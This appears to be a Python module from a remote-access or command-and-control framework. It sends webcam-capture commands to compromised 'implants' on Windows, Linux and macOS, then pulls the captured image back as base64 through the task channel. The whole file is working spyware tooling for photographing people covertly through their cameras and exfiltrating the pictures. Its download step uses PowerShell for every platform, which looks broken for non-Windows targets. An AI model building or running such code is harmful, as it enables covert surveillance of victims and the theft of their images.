"""
Webcam Capture — Capture images from webcam
"""

import time
from typing import Dict, Any, Optional

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class WebcamCapture:
    """
    Webcam capture module
    
    Methods:
    - Windows: DirectShow, PowerShell
    - Linux: v4l2, ffmpeg
    - macOS: isightcapture, ffmpeg
    """
    
    @staticmethod
    def capture_windows(implant_id: str, method: str = "powershell") -> Optional[int]:
        """
        Capture webcam on Windows
        
        Args:
            implant_id: Beacon ID
            method: Capture method
            
        Returns:
            Task ID or None
        """
        if method == "powershell":
            return manager.add_task(
                implant_id,
                'powershell -command "$c = New-Object WebCam; $c.Capture(\'webcam.jpg\')"'
            )
        else:
            return manager.add_task(implant_id, "webcam.exe -o webcam.jpg")
    
    @staticmethod
    def capture_linux(implant_id: str, method: str = "ffmpeg") -> Optional[int]:
        """
        Capture webcam on Linux
        
        Args:
            implant_id: Beacon ID
            method: Capture method
            
        Returns:
            Task ID or None
        """
        if method == "ffmpeg":
            return manager.add_task(implant_id, "ffmpeg -f v4l2 -i /dev/video0 -frames 1 webcam.jpg")
        else:
            return manager.add_task(implant_id, "fswebcam webcam.jpg")
    
    @staticmethod
    def capture_macos(implant_id: str, method: str = "ffmpeg") -> Optional[int]:
        """
        Capture webcam on macOS
        
        Args:
            implant_id: Beacon ID
            method: Capture method
            
        Returns:
            Task ID or None
        """
        if method == "ffmpeg":
            return manager.add_task(implant_id, "ffmpeg -f avfoundation -i 0 -frames 1 webcam.jpg")
        else:
            return manager.add_task(implant_id, "imagesnap webcam.jpg")
    
    @staticmethod
    def capture(implant_id: str) -> Optional[int]:
        """
        Auto-detect platform and capture webcam
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        implant = manager.get(implant_id)
        if not implant:
            return None
        
        platform = implant.get("platform", "windows").lower()
        
        if platform == "windows":
            return WebcamCapture.capture_windows(implant_id)
        elif platform == "linux":
            return WebcamCapture.capture_linux(implant_id)
        elif platform == "macos":
            return WebcamCapture.capture_macos(implant_id)
        else:
            return None
    
    @staticmethod
    def capture_and_download(implant_id: str) -> Dict[str, Any]:
        """
        Capture webcam and download image
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Status dictionary with file info
        """
        results = {}
        
        # Capture
        task_id = WebcamCapture.capture(implant_id)
        if task_id:
            results["capture_task"] = task_id
            time.sleep(2)
            
            # Download
            download_task = manager.add_task(
                implant_id,
                'powershell -command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'webcam.jpg\'))"'
            )
            if download_task:
                results["download_task"] = download_task
                time.sleep(2)
                result = db.query("SELECT result FROM tasks WHERE id=?", (download_task,))
                if result and result[0][0]:
                    results["image_b64"] = result[0][0]
        
        return results
